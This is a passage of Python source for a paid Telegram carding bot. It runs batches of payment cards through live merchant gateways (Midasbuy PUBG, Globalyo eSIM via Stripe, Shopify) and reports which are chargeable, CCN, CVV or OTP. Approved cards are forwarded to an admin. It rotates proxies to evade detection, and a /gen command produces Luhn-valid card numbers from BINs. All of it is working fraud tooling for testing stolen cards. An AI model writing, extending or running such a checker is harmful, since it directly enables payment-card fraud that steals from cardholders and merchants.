                    "❌ <b>player.txt فاضي أو غير موجود</b>\n\n"
                    "ضيف IDs أو غيّر للـSingle من <code>/mdset</code>"),
                    parse_mode='HTML')
                return
        elif not player:
            bot.reply_to(message, premium_emoji(
                "❌ <b>Midasbuy player not set</b>\n\n"
                "Send first:\n<code>/mdset</code>"), parse_mode='HTML')
            return
        pinned_check = get_user_midas_account(user_id)
        if not pinned_check and not is_midas_account_available():
            bot.reply_to(message, premium_emoji(
                "❌ <b>No midas accounts</b>\n\n"
                "Upload <code>midas.txt</code> with <code>email:password</code> per line,\n"
                "or pin one with <code>/mdacc email:pass</code>."))
            return
        # ✨ لو مفيش حاجة صاحية، وقف برسالة واضحة
        if not pinned_check:
            try:
                import gates.midas.pubg as _mg
                if _mg.get_awake_accounts_count() == 0:
                    bot.reply_to(message, premium_emoji(
                        "😴 <b>All midas accounts are sleeping (SYSTEM_REVIEW)</b>\n\n"
                        "Use <code>/mdacc sleep</code> to see them, "
                        "or <code>/mdacc wake email</code> to force wake."
                    ), parse_mode='HTML')
                    return
            except Exception:
                pass

        input_text = ""
        if message.reply_to_message and message.reply_to_message.text:
            input_text = message.reply_to_message.text
        else:
            parts = message.text.split(maxsplit=1)
            if len(parts) > 1:
                input_text = parts[1].strip()
        if not input_text:
            bot.reply_to(message, premium_emoji(
                "❌ Usage:\n<code>/md CARD</code>"), parse_mode='HTML'); return

        account_override = None
        card_lines = []
        for line in input_text.splitlines():
            line = line.strip()
            if not line:
                continue
            if re.match(r'^[\w.+\-]+@[\w.\-]+\.\w+:\S+$', line):
                account_override = line
            else:
                card_lines.append(line)

        cards = parse_card_formats("\n".join(card_lines))
        if not cards:
            bot.reply_to(message, premium_emoji("❌ No valid cards found.")); return
        if len(cards) > 100:
            cards = cards[:100]

        checker = MidasChecker(bot, user_id, message, account_override=account_override)
        register_checker(user_id, checker)

        if account_override:
            acc_info = f"inline: {account_override.split(':', 1)[0]}"
        elif get_user_midas_account(user_id):
            acc_info = f"pinned: {get_user_midas_account(user_id).split(':', 1)[0]}"
        else:
            acc_info = "auto-rotate (midas.txt)"
        if mode == "txt":
            from gates.midas.pubg import load_players_txt
            n = len(load_players_txt())
            player_disp = f"rotate ({n} IDs from player.txt)"
        else:
            player_disp = (player.get("username") or player["openid"]) if player else "?"
        bot.reply_to(message, premium_emoji(
            f"🎮 <b>Midasbuy PUBG</b>\n\n"
            f"📁 Cards: <b>{len(cards)}</b>\n"
            f"🆔 Player: <code>{player_disp}</code>\n"
            f"🔑 Account: {acc_info}\n\n"
            f"⏳ Setting up session..."), parse_mode='HTML')

        t = threading.Thread(target=checker.run, args=(cards,))
        t.daemon = True
        t.start()
    finally:
        user_lock_release(user_id, user_lock)


# ==================== Globalyo eSIM Checker ====================
GLOBALYO_DEFAULT_COUNTRY = "Egypt"
GLOBALYO_DEFAULT_PACKAGE = 0


class GlobalyoChecker:
    def __init__(self, bot_instance, user_id, message_context,
                 country=GLOBALYO_DEFAULT_COUNTRY,
                 package_index=GLOBALYO_DEFAULT_PACKAGE,
                 user_email=""):
        self.bot_instance = bot_instance
        self.user_id = user_id
        self.message_context = message_context
        self._stop_event = threading.Event()
        self.stats = {
            'charge': 0, 'insufficient': 0, 'ccn': 0,
            'expired': 0, 'otp': 0, 'declined': 0,
            'total': 0, 'processed': 0,
        }
        self.processing_message_id = None
        self.is_single_card = False
        self.is_first_card = True
        self.current_result = "Starting..."
        self.country = country
        self.package_index = package_index
        self.user_email = user_email
        # بروكسيات المستخدم من الملف الشخصي
        self.proxies = get_gateway_proxies(user_id, 'globalyo')
        self.approved_cards = []
        # fallback: لو مفيش، خليها فاضية (البوت هيوقف قبل الفحص أصلاً)
    def stop(self):
        self._stop_event.set()

    def is_stopped(self):
        return self._stop_event.is_set()

    def update_status(self):
        pass

    def update_processing_message(self, cc):
        mes = types.InlineKeyboardMarkup(row_width=1)
        cm1 = types.InlineKeyboardButton(
            f"• {cc} | {self.current_result[:28]} •",
            callback_data='_u8_ignore', style="primary"
        )
        cm2 = types.InlineKeyboardButton(
            f"𝐂𝐇𝐀𝐑𝐆𝐄𝐃 : [ {self.stats['charge']} ]",
            callback_data='_x_ignore_charge', style="success",
            icon_custom_emoji_id="5472030678633684592"
        )
        cm3 = types.InlineKeyboardButton(
            f"𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 : [ {self.stats['insufficient']} ]",
            callback_data='_x_ignore_insuf', style="success",
            icon_custom_emoji_id="5888604607554262373"
        )
        cm4 = types.InlineKeyboardButton(
            f"CCN : [ {self.stats['ccn']} ]",
            callback_data='_x_ignore_ccn', style="success",
            icon_custom_emoji_id="5472250091332993630"
        )
        cm5 = types.InlineKeyboardButton(
            f"OTP : [ {self.stats['otp']} ]",
            callback_data='_x_ignore_otp', style="success",
            icon_custom_emoji_id="6267039884016358504"
        )
        cm6 = types.InlineKeyboardButton(
            f"𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃 : [ {self.stats['declined']} ]",
            callback_data='_x_ignore_dead', style="danger",
            icon_custom_emoji_id="5042112436648281096"
        )
        cm7 = types.InlineKeyboardButton(
            f"Remaining: [ {self.stats['total'] - self.stats['processed']} ]",
            callback_data='_x_ignore_rem', style="primary",
            icon_custom_emoji_id="5382194935057372936"
        )
        cm8 = types.InlineKeyboardButton(
            "Stop", callback_data=f'stop_{self.user_id}',
            style="danger", icon_custom_emoji_id="6084515769780013003"
        )
        mes.add(cm1, cm2, cm3, cm4, cm5, cm6, cm7, cm8)
        text_content = premium_emoji(
            f"⏳ <b>Wait for processing...</b>\n\n"
            f"👑 <b>By:</b> @WTF_Ughh\n"
            f"⚙️ <b>Gateway:</b> Globalyo eSIM [{self.country}] ⚡"
        )
        try:
            if not self.processing_message_id:
                msg = self.bot_instance.send_message(
                    self.user_id, text_content,
                    reply_markup=mes, parse_mode='HTML'
                )
                self.processing_message_id = msg.message_id
            else:
                self.bot_instance.edit_message_text(
                    chat_id=self.user_id,
                    message_id=self.processing_message_id,
                    text=text_content,
                    reply_markup=mes
                )
        except Exception as e:
            logging.warning(f"[Globalyo] update_processing_message failed: {e}")
            self.processing_message_id = None

    def process_card(self, cc):
        if self.is_stopped():
            return False

        expiry_time = get_subscription(self.user_id)
        if not expiry_time:
            try:
                self.bot_instance.send_message(
                    self.user_id, "Your subscription has ended. Stopping scan."
                )
            except Exception:
                pass
            self.stop()
            return False

        try:
            if self.is_first_card:
                time.sleep(random.uniform(0, 1))
                self.is_first_card = False

            expiry_dt = (
                datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f')
                if '.' in expiry_time
                else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            )
            if datetime.now() >= expiry_dt:
                try:
                    self.bot_instance.send_message(
                        self.user_id, "Your subscription expired during the scan. Stopping."
                    )
                except Exception:
                    pass
                remove_subscription(self.user_id)
                self.stop()
                return False

            proxy_to_use = random.choice(self.proxies) if self.proxies else None
            # لو الإيميل مش موجود في الـ instance، هاته من الإعدادات
            email_to_use = self.user_email
            if not email_to_use:
                email_to_use = get_user_email(self.user_id) or ""

            if not email_to_use:
                # ما فيش إيميل محفوظ → نوقف ونطلب من المستخدم
                try:
                    markup = types.InlineKeyboardMarkup()
                    markup.add(
                        types.InlineKeyboardButton(
                            "⚙️ اذهب للإعدادات",
                            callback_data=f"settings_{self.user_id}_{self.user_id}",
                            style="primary",
                            icon_custom_emoji_id="5226702984204797593"
                        )
                    )
                    self.bot_instance.send_message(
                        self.user_id,
                        premium_emoji(
                            "❌ <b>ما عندكش إيميل محفوظ</b>\n\n"
                            "Globalyo eSIM محتاج إيميل عشان يتبعتلك الشريحة.\n\n"
                            "اذهب لـ ⚙️ Settings → 📧 الإيميل → ضيف إيميلك، وبعدها ارفع الملف تاني."
                        ),
                        reply_markup=markup,
                        parse_mode='HTML'
                    )
                except Exception:
                    pass
                self.stop()
                return False

            result = globalyo_charge(
                cc,
                email=email_to_use,
                country=self.country,
                package_index=self.package_index,
                proxy_str=proxy_to_use,
            )

            errors_logger.info(
                f"[Globalyo] User {self.user_id} card {cc} -> "
                f"{json.dumps(result, ensure_ascii=False)}"
            )

            gateway_card_info = result.get('card_info', {})
            bank = gateway_card_info.get('bank_name', "Unknown Bank")
            scheme = gateway_card_info.get('scheme', "Unknown")
            card_type = gateway_card_info.get('type', "Unknown")
            country = gateway_card_info.get('country_full_name', "Unknown Country")
            emoji = gateway_card_info.get('country_flag', "🌍")
            level = gateway_card_info.get('level', "Unknown")
            bin_format = gateway_card_info.get('bin_format', f"{cc[:6]} - {scheme} - {card_type}")
            proxy_ip = result.get('proxy_ip', 'Direct')
            formatted_ip = format_ip_display(proxy_ip)

            if bank == "Unknown Bank" or scheme == "Unknown":
                bin_info_fallback = get_bin_info(cc[:6])
                bank = bin_info_fallback['bank'] if bank == "Unknown Bank" else bank
                scheme = bin_info_fallback['scheme'] if scheme == "Unknown" else scheme
                card_type = bin_info_fallback['type'] if card_type == "Unknown" else card_type
                country = bin_info_fallback['country'] if country == "Unknown Country" else country
                emoji = bin_info_fallback['emoji'] if emoji == "🌍" else emoji

            self.stats['processed'] += 1
            self.update_status()

            gateway_status = result.get('status', 'declined')
            result_type = result.get('result_type', '')
            gateway_message = result.get('message', '')
            self.current_result = gateway_message or gateway_status

            result_type_for_admin = None
            is_important_result = False

            if gateway_status == 'approved':
                self.approved_cards.append(cc)
                if result_type == "CHARGE":
                    msg_result = "#CHARGE"
                    status_emoji = "𝐂𝐇𝐀𝐑𝐆𝐄𝐃 💸🔥"
                    self.stats['charge'] += 1
                    result_type_for_admin = "CHARGE"
                    is_important_result = True
                elif result_type == "INSUFFICIENT_FUNDS":
                    msg_result = "#INSUFFICIENT_FUNDS"
                    status_emoji = "𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 𝐅𝐔𝐍𝐃𝐒 ✅"
                    self.stats['insufficient'] += 1
                    result_type_for_admin = "INSUFFICIENT_FUNDS"
                    is_important_result = True
                elif result_type == "CCN":
                    msg_result = "#CCN"
                    status_emoji = "𝗖𝗖𝗡 ✅"
                    self.stats['ccn'] += 1
                    result_type_for_admin = "CCN"
                    is_important_result = True
                elif result_type == "OTP":
                    msg_result = "#OTP"
                    status_emoji = "𝐎𝐓𝐏 𝐑𝐄𝐐𝐔𝐈𝐑𝐄𝐃 🔑"
                    self.stats['otp'] += 1
                    result_type_for_admin = "OTP"
                    is_important_result = True
                elif result_type == "EXPIRED":
                    msg_result = "#EXPIRED"
                    status_emoji = "𝐄𝐗𝐏𝐈𝐑𝐄𝐃 ✅"
                    self.stats['expired'] += 1
                    result_type_for_admin = "EXPIRED"
                    is_important_result = True
                else:
                    msg_result = "#CVV"
                    status_emoji = "𝐂𝐕𝐕 ✅"
                    self.stats['ccn'] += 1
                    result_type_for_admin = "CVV"
                    is_important_result = True
            else:
                msg_result = "#Declined"
                status_emoji = "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃 ❌"
                self.stats['declined'] += 1
                if gateway_message and self.is_single_card:
                    decline_reason = gateway_message
                    if len(decline_reason) > 50:
                        decline_reason = decline_reason[:50] + "..."
                    msg_result = f"#Declined - {decline_reason}"

            send_to_user = self.is_single_card or is_important_result

            if send_to_user:
                user_username = getattr(self.message_context.from_user, 'username', None)
                user_display = f"@{user_username}" if user_username else f"User ID: {self.user_id}"

                sections = [
                    ("💳 CARD", cc),
                    ("✨ STATUS", status_emoji),
                    ("📝 RESULT", msg_result),
                    ("⚙️ GATEWAY", f"Globalyo eSIM [{self.country}] 💰"),
                    ("🌐 IP", f"{formatted_ip} [LIVE]"),
                    ("SEPARATOR", ""),
                    ("📊 BIN", bin_format),
                    ("🌍 COUNTRY", f"{country} - {emoji}"),
                    ("🏦 BANK", bank),
                    ("SEPARATOR", ""),
                    ("🤵 BY", user_display),
                ]
                msg_content = format_bot_message("💳 CARD CHECK RESULT", sections)
                try:
                    self.bot_instance.send_message(self.user_id, msg_content, parse_mode='HTML')
                except Exception as e:
                    logging.error(f"[Globalyo] send result failed: {e}")

            if gateway_status == 'approved' and result_type_for_admin in [
                "CHARGE", "INSUFFICIENT_FUNDS", "CCN", "OTP", "CVV", "EXPIRED"
            ]:
                send_to_admin_charge(
                    cc,
                    result_type_for_admin,
                    bank, scheme, card_type, country, emoji,
                    "Globalyo eSIM 💰",
                    self.user_id,
                    getattr(self.message_context.from_user, 'username', None) or "N/A",
                    level,
                )

            if not self.is_single_card:
                self.update_processing_message(cc)

            time.sleep(random.randint(0, 1))

        except Exception as e:
            logging.error(f"[Globalyo] process_card error for {cc}: {e}")
            try:
                self.bot_instance.send_message(
                    self.user_id, f"❌ حدث خطأ أثناء فحص البطاقة: {cc}"
                )
            except Exception:
                pass

        return not self.is_stopped()

    def run(self, cards_list):
        try:
            self.stats['total'] = len(cards_list)
            self.is_single_card = (self.stats['total'] == 1)
            self.is_first_card = True

            if self.stats['total'] == 0:
                try:
                    self.bot_instance.send_message(self.user_id, "No valid cards found to process.")
                except Exception:
                    pass
                self.stop()
                return

            max_cards = 100
            if self.stats['total'] > max_cards:
                try:
                    self.bot_instance.send_message(
                        self.user_id,
                        f"⚠️ You provided {len(cards_list)} cards. Only the first {max_cards} will be processed."
                    )
                except Exception:
                    pass
                cards_list = cards_list[:max_cards]
                self.stats['total'] = len(cards_list)
                self.is_single_card = (self.stats['total'] == 1)

            if not self.is_single_card:
                self.update_status()
                self.update_processing_message("Starting...")

            for cc in cards_list:
                if self.is_stopped():
                    try:
                        self.bot_instance.send_message(self.user_id, "Scan stopped.")
                    except Exception:
                        pass
                    break
                if not self.process_card(cc):
                    break
            send_approved_summary_file(
                self.bot_instance, self.user_id, "Globalyo eSIM",
                self.approved_cards, force=False
            )
            if not self.is_stopped():
                try:
                    self.bot_instance.send_message(
                        self.user_id, "Scanning complete! All cards have been processed."
                    )
                except Exception:
                    pass

        except Exception as e:
            logging.error(f"[Globalyo] run error: {e}")
            try:
                self.bot_instance.send_message(
                    self.user_id, "❌ An error occurred while processing your request."
                )
            except Exception:
                pass
        finally:
            unregister_checker(self.user_id, self)


# ==================== /gl — Globalyo eSIM (with country selection) ====================
globalyo_pending = {}
globalyo_pending_lock = threading.Lock()
GLOBALYO_PENDING_TTL = 300


def _globalyo_cleanup_pending():
    now = time.time()
    with globalyo_pending_lock:
        expired = [uid for uid, data in globalyo_pending.items()
                   if now - data['ts'] > GLOBALYO_PENDING_TTL]
        for uid in expired:
            del globalyo_pending[uid]


@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/gl') or m.text.startswith('.gl')))
def globalyo_checker_handler(message):
    bot.reply_to(
        message,
        premium_emoji(
            "⚠️ <b>Globalyo eSIM is temporarily disabled.</b>\n\n"
            "Stripe has restricted the merchant's integration. "
            "The gateway will be re-enabled once the merchant fixes it."
        ),
        parse_mode='HTML'
    )
def globalyo_email_received(message):
    user_id = message.from_user.id
    with globalyo_pending_lock:
        pending = globalyo_pending.get(user_id)

    if not pending:
        return

    email = message.text.strip()

    # تحقق من صحة الإيميل
    if not re.match(r'^[\w\.\-\+]+@[\w\.\-]+\.\w+$', email):
        bot.reply_to(
            message,
            premium_emoji("❌ <b>إيميل غير صالح.</b>\nأرسله تاني (مثال: name@gmail.com)"),
            parse_mode='HTML'
        )
        return

    _globalyo_cleanup_pending()

    # احفظه في إعدادات المستخدم عشان مش يتسأل تاني
    set_user_email(user_id, email)

    with globalyo_pending_lock:
        if user_id not in globalyo_pending:
            return
        globalyo_pending[user_id]['email'] = email
        globalyo_pending[user_id]['stage'] = 'awaiting_country'
        globalyo_pending[user_id]['ts'] = time.time()

    markup = types.InlineKeyboardMarkup(row_width=3)
    markup.add(
        types.InlineKeyboardButton("🇪🇬 Egypt", callback_data="glo_country_Egypt", style="success"),
        types.InlineKeyboardButton("🇴🇲 Oman", callback_data="glo_country_Oman", style="primary"),
        types.InlineKeyboardButton("🇮🇶 Iraq", callback_data="glo_country_Iraq", style="danger"),
    )
    markup.add(
        types.InlineKeyboardButton("❌ Cancel", callback_data="glo_cancel", style="danger")
    )

    bot.reply_to(
        message,
        premium_emoji(
            f"✅ <b>الإيميل:</b> <code>{email}</code>\n\n"
            f"🌍 <b>اختر الدولة المطلوبة:</b>"
        ),
        reply_markup=markup,
        parse_mode='HTML'
    )
@bot.callback_query_handler(func=lambda call: call.data.startswith("glo_country_"))
def globalyo_country_selected(call):
    user_id = call.from_user.id
    country = call.data.split("glo_country_", 1)[1]

    if country not in ("Egypt", "Oman", "Iraq"):
        bot.answer_callback_query(call.id, "❌ دولة غير مدعومة")
        return

    _globalyo_cleanup_pending()

    with globalyo_pending_lock:
        pending = globalyo_pending.get(user_id)

    if not pending:
        bot.answer_callback_query(call.id, "⏳ انتهت صلاحية الطلب. أرسل /gl مرة أخرى.", show_alert=True)
        try:
            bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
        except Exception:
            pass
        return

    if is_user_busy(user_id):
        bot.answer_callback_query(call.id, "❌ لديك عملية فحص نشطة بالفعل.", show_alert=True)
        return

    with globalyo_pending_lock:
        pending = globalyo_pending.pop(user_id, None)

    if not pending:
        bot.answer_callback_query(call.id, "⏳ انتهت صلاحية الطلب.", show_alert=True)
        return

    cards = pending['cards']
    user_email = pending.get('email')

    if not user_email:
        bot.answer_callback_query(call.id, "❌ ما تم استلام الإيميل. ابدأ من جديد بـ /gl", show_alert=True)
        return

    try:
        bot.edit_message_text(
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            text=premium_emoji(
                f"✅ <b>تم استلام طلبك</b>\n\n"
                f"📧 <b>الإيميل:</b> <code>{user_email}</code>\n"
                f"🌍 <b>الدولة:</b> {country}\n"
                f"💳 <b>عدد البطاقات:</b> {len(cards)}\n\n"
                f"🚀 <i>جاري بدء الفحص الآن...</i>"
            ),
            parse_mode='HTML'
        )
    except Exception:
        pass
    checker = GlobalyoChecker(bot, user_id, call.message, country=country, package_index=0, user_email=user_email)
    register_checker(user_id, checker)
    threading.Thread(target=checker.run, args=(cards,), daemon=True).start()
    bot.answer_callback_query(call.id, f"✅ {country}")


@bot.callback_query_handler(func=lambda call: call.data == "glo_cancel")
def globalyo_cancel_selection(call):
    user_id = call.from_user.id
    with globalyo_pending_lock:
        globalyo_pending.pop(user_id, None)
    try:
        bot.edit_message_text(
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            text=premium_emoji("❌ تم إلغاء الطلب."),
            parse_mode='HTML'
        )
    except Exception:
        pass
    bot.answer_callback_query(call.id, "تم الإلغاء")


def generate_card_number(bin_prefix, length=16):
    if len(bin_prefix) > length:
        bin_prefix = bin_prefix[:length]
    remaining_length = length - len(bin_prefix)
    while True:
        random_digits = ''.join([str(random.randint(0, 9)) for _ in range(remaining_length - 1)])
        card_without_checksum = bin_prefix + random_digits
        total = 0
        reversed_digits = card_without_checksum[::-1]
        for i, digit in enumerate(reversed_digits):
            n = int(digit)
            if i % 2 == 0:
                n *= 2
                if n > 9:
                    n -= 9
            total += n
        checksum = (10 - (total % 10)) % 10
        card_number = card_without_checksum + str(checksum)
        if luhn_check(card_number):
            return card_number

def generate_expiry_date(month_input=None, year_input=None):
    current_year = datetime.now().year % 100
    current_month = datetime.now().month
    if month_input and month_input.isdigit():
        month = int(month_input)
        if month < 1 or month > 12:
            month = random.randint(1, 12)
    else:
        month = random.randint(1, 12)
    if year_input and year_input.isdigit():
        year = int(year_input)
        if len(year_input) == 4:
            year = year % 100
        if year < current_year:
            year = current_year
    else:
        year = random.randint(current_year, current_year + 5)
    if year == current_year and month < current_month:
        month = random.randint(current_month, 12)
    return f"{month:02d}", f"{year:02d}"

def generate_cards(bin_input, month_input=None, year_input=None, count=10):
    cards = []
    bin_clean = re.sub(r'[^0-9]', '', bin_input)
    if len(bin_clean) < 6:
        return []
    for _ in range(count):
        card_number = generate_card_number(bin_clean)
        month, year = generate_expiry_date(month_input, year_input)
        cvv = f"{random.randint(0, 999):03d}"
        cards.append(f"{card_number}|{month}|{year}|{cvv}")
    return cards

@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/gen') or m.text.startswith('.gen')))
def handle_gen_command(message):
    user_id = message.from_user.id
    if not check_membership(user_id, message.chat.id):
        return
    wait_msg = bot.reply_to(message, "⏳ جاري توليد البطاقات...")
    command_parts = message.text.split(maxsplit=1)
    if len(command_parts) < 2:
        bot.edit_message_text("❌ Usage: /gen [BIN]|[MM]|[YYYY] [count] or /gen [BIN] [count]",
                     chat_id=message.chat.id, message_id=wait_msg.message_id)
        return
    input_text = command_parts[1].strip()
    count = 10
    count_match = re.search(r'(\d+)$', input_text)
    if count_match:
        try:
            extracted_count = int(count_match.group(1))
            if 1 <= extracted_count <= 500:
                count = extracted_count
                input_text = input_text[:input_text.rfind(count_match.group(1))].strip()
        except:
            pass
    delimiters = ['|', '/', ':', ' ']
    pattern = '|'.join(map(re.escape, delimiters))
    parts = re.split(pattern, input_text)
    bin_part = parts[0].strip() if len(parts) > 0 else ''
    month_part = parts[1].strip() if len(parts) > 1 else None
    year_part = parts[2].strip() if len(parts) > 2 else None
    bin_clean = re.sub(r'[^0-9]', '', bin_part)
    if not bin_clean or len(bin_clean) < 6:
        bot.edit_message_text("❌ Invalid BIN. Please provide at least 6 digits.", 
                              chat_id=message.chat.id, message_id=wait_msg.message_id)
        return
    if count > 500:
        bot.edit_message_text("❌ Maximum cards per request is 500.", 
                              chat_id=message.chat.id, message_id=wait_msg.message_id)
        return
    try:
        cards = generate_cards(bin_clean, month_part, year_part, count=count)
    except Exception as e:
        logging.error(f"Error generating cards: {e}")
        bot.edit_message_text(f"❌ Error generating cards: {str(e)}", 
                              chat_id=message.chat.id, message_id=wait_msg.message_id)
        return
    if not cards:
        bot.edit_message_text("❌ Failed to generate cards. Please check your input.", 
                              chat_id=message.chat.id, message_id=wait_msg.message_id)
        return
    bin_info = get_bin_info(bin_clean[:6])
    cards_text = "\n".join(cards)
    bin_display = f"{bin_clean[:6]} - {bin_info['scheme']} - {bin_info['type']} - {bin_info['level']}"
    country_display = f"{bin_info['country']} - {bin_info['emoji']}"
    bot.delete_message(chat_id=message.chat.id, message_id=wait_msg.message_id)
    if count <= 50:
        result_msg = f"""◆ 𝑮𝑬𝑵𝑬𝑹𝑨𝑻𝑬𝑫 {count} 𝑪𝑨𝑹𝑫𝑺 ◆

{cards_text}

━━━━━━━━━━━━━━━━━
◆ 𝑩𝑰𝑵 ➜ {bin_display}
◆ 𝑪𝑶𝑼𝑵𝑻𝑹𝒀 ➜ {country_display}
◆ 𝑩𝑨𝑵𝑲 ➜ {bin_info['bank']}
━━━━━━━━━━━━━━━━━
◆ 𝑮𝑬𝑵𝑬𝑹𝑨𝑻𝑬𝑫 𝑩𝒀: @{message.from_user.username if message.from_user.username else 'User'}
━━━━━━━━━━━━━━━━━
◆ 𝑫𝑬𝑽 ➜ @WTF_Ughh"""
        bot.send_message(message.chat.id, result_msg, parse_mode='HTML')
    else:
        filename = f"generated_cards_{bin_clean[:6]}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        filepath = os.path.join('user_files', filename)
        with open(filepath, 'w', encoding='utf-8') as f:
            f.write(cards_text)
        sections = [
            ("𝑩𝑰𝑵", bin_display),
            ("𝑪𝑶𝑼𝑵𝑻𝑹𝒀", country_display),
            ("𝑩𝑨𝑵𝑲", bin_info['bank']),
            ("SEPARATOR", ""),
            ("𝑮𝑬𝑵𝑬𝑹𝑨𝑻𝑬𝑫 𝑩𝒀", f"@{message.from_user.username if message.from_user.username else 'User'}"),
            ("SEPARATOR", ""),
            ("𝑫𝑬𝑽", "WTF_Ughh")
        ]
        caption = format_bot_message(f"✅ GENERATED {count} CARDS", sections)
        with open(filepath, 'rb') as f:
            bot.send_document(message.chat.id, f, caption=caption, parse_mode='HTML')
        try:
            os.remove(filepath)
        except:
            pass


# ==================== Paid commands handlers ====================

@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/sh') or m.text.startswith('.sh')))
def shopify_checker(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks: user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
        if not user_lock_acquire(user_id, user_lock):
            bot.reply_to(message, premium_emoji("⚠️ لديك عملية قيد المعالجة بالفعل. الرجاء الانتظار حتى انتهاء العملية الحالية."))
            return
        try:
            if not require_proxies_or_warn(message.chat.id, user_id):
                return    
            if not check_membership(user_id, message.chat.id): return
            expiry_time = get_subscription(user_id)
            if not expiry_time:
                bot.reply_to(message, premium_emoji(text=f"❌ You need a valid subscription. Contact: @WTF_Ughh"))
                return
            input_text = ""
            if message.reply_to_message:
                if message.reply_to_message.text: input_text = message.reply_to_message.text
                elif message.reply_to_message.document: return handle_document(message.reply_to_message)
            else:
                command_parts = message.text.split(maxsplit=1)
                if len(command_parts) > 1: input_text = command_parts[1].strip()
            cards_to_check = parse_card_formats(input_text)
            if not cards_to_check:
                bot.reply_to(message, premium_emoji("❌ No valid cards found."))
                return
            if is_user_busy(user_id):
                bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل."))
                return
            checker = ShopiChecker(bot, user_id, message)
            register_checker(user_id, checker)
            bot.reply_to(message, premium_emoji(f"Received {len(cards_to_check)} cards. Starting Shopify check process..."))
            threading.Thread(target=checker.run, args=(cards_to_check,), daemon=True).start()
        finally: user_lock_release(user_id, user_lock)

@bot.message_handler(commands=["cc"])
def shopify_single_cc(message):
    shopify_checker(message)

@bot.message_handler(commands=["proxy", ".proxy"])
def proxy_check_cmd(message):
    if message.from_user.id != admin_id:
        return bot.reply_to(message, "⛔ Admin only")

    try:
        from gates.midas.proxy_check import check_many
        from gates.shopify.shopi import load_proxies
    except Exception as e:
        return bot.reply_to(message, f"❌ import failed: {e}")

    args = (message.text or "").split()[1:]
    deep_mode = "--deep" in args or "--shopi" in args

    proxies = load_proxies(force_reload=True)
    if not proxies:
        return bot.reply_to(message, premium_emoji("❌ <b>proxy.txt فاضي</b>"))

    total = len(proxies)
    hint = "" if deep_mode else "\n\n💡 <i>Tip: use <code>/proxy --deep</code> for a deeper check</i>"
    chain = "TCP → HTTP → SOCKS5" + ("  → Shopify" if deep_mode else "")

    status = bot.reply_to(
        message,
        premium_emoji(
            f"🔍 <b>Proxy Health Check</b>\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"📦 <b>Total:</b> {total}\n"
            f"🔗 <b>Chain:</b> {chain}\n"
            f"⚡ <b>Workers:</b> 20\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"⏳ Starting..."
            f"{hint}"
        ),
        parse_mode='HTML'
    )

    def _worker():
        alive, dead = [], []
        done = 0
        last_edit = 0

        for res in check_many(proxies, workers=20,
                              try_socks5=True, shopi_fallback=False):
            done += 1
            (alive if res["ok"] else dead).append(res)

            now = time.time()
            if now - last_edit > 2 or done == total:
                try:
                    pct = int(done / total * 100) if total else 0
                    bar_filled = int(pct / 10)
                    bar = "█" * bar_filled + "░" * (10 - bar_filled)
                    bot.edit_message_text(
                        premium_emoji(
                            f"🔍 <b>Proxy Health Check</b>\n"
                            f"━━━━━━━━━━━━━━━━━━\n"
                            f"📊 <b>Progress:</b> {done}/{total}  ({pct}%)\n"
                            f"<code>{bar}</code>\n"
                            f"✅ <b>Alive:</b> {len(alive)}  |  ❌ <b>Dead:</b> {len(dead)}\n"
                            f"━━━━━━━━━━━━━━━━━━"
                        ),
                        chat_id=status.chat.id,
                        message_id=status.message_id,
                        parse_mode='HTML'
                    )
                    last_edit = now
                except Exception:
                    pass

        # ── optional shopi second opinion for TCP-OK proxies that failed ipify ──
        if deep_mode:
            candidates = [r["proxy"] for r in dead if r["tcp_ok"]]
            if candidates:
                try:
                    bot.edit_message_text(
                        premium_emoji(
                            f"🔁 <b>Deep Check — Shopify Fallback</b>\n"
                            f"━━━━━━━━━━━━━━━━━━\n"
                            f"🎯 <b>Candidates:</b> {len(candidates)} TCP-alive\n"
                            f"☁️ <b>Via:</b> Heroku endpoint\n"
                            f"⏳ <i>This may take a while...</i>"
                        ),
                        chat_id=status.chat.id,
                        message_id=status.message_id,
                        parse_mode='HTML'
                    )
                except Exception:
                    pass

                try:
                    from gates.shopify.shopi import test_proxies_batch
                    batch = test_proxies_batch(candidates, workers=10, timeout=12)
                except Exception as e:
                    logging.error(f"[proxy_check] shopi batch failed: {e}")
                    batch = []

                still_dead = []
                for r in dead:
                    if not r["tcp_ok"]:
                        still_dead.append(r)
                        continue
                    found = next((b for b in batch if b["proxy"] == r["proxy"]), None)
                    if found and found["status"] == "alive":
                        r.update(ok=True, scheme="shopi", via="shopi",
                                 ip="(shopi)",
                                 latency_ms=found.get("latency_ms", 0),
                                 error="")
                        alive.append(r)
                    elif found and found["status"] == "unknown":
                        still_dead.append(r)
                    else:
                        r["error"] = f"shopi: {(found or {}).get('reason', '')[:50]}"
                        still_dead.append(r)
                dead = still_dead

        # ── write alive-only back to proxy.txt (atomic) ──
        try:
            if alive:
                tmp = "proxy.txt.tmp"
                with open(tmp, "w", encoding="utf-8") as f:
                    for r in alive:
                        f.write(r["proxy"] + "\n")
                os.replace(tmp, "proxy.txt")
            else:
                open("proxy.txt", "w", encoding="utf-8").close()
            load_proxies(force_reload=True)
        except Exception as e:
            logging.error(f"[proxy_check] write failed: {e}")

        # ── report ──
        avg = sum(r["latency_ms"] for r in alive) // len(alive) if alive else 0
        schemes = {}
        for r in alive:
            k = r.get("via") or r.get("scheme") or "?"
            schemes[k] = schemes.get(k, 0) + 1
        scheme_str = " ".join(f"{k}:{v}" for k, v in schemes.items()) or "—"
